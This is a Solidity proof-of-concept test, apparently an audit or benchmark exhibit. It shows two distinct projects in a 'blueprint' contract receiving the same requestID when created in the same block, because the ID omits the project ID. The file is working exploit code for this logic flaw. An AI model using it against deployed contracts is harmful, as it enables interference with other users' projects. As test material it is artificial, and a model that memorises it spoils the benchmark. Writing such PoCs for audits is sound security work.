// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        _victim(user);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("projA");
        bytes32 pidB = keccak256("projB");
        string memory rec = "base64RecParam";
        string memory url = "app.crestal.network";

        // proposalRequest's requestID omits projectId, so two distinct projects
        // created in the same block with the same payload collide.
        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pidA, rec, url);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pidB, rec, url);
        vm.stopPrank();

        assertEq(req1, req2, "requestID collision did not occur");

        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "projects do not share the colliding requestID");
    }
}
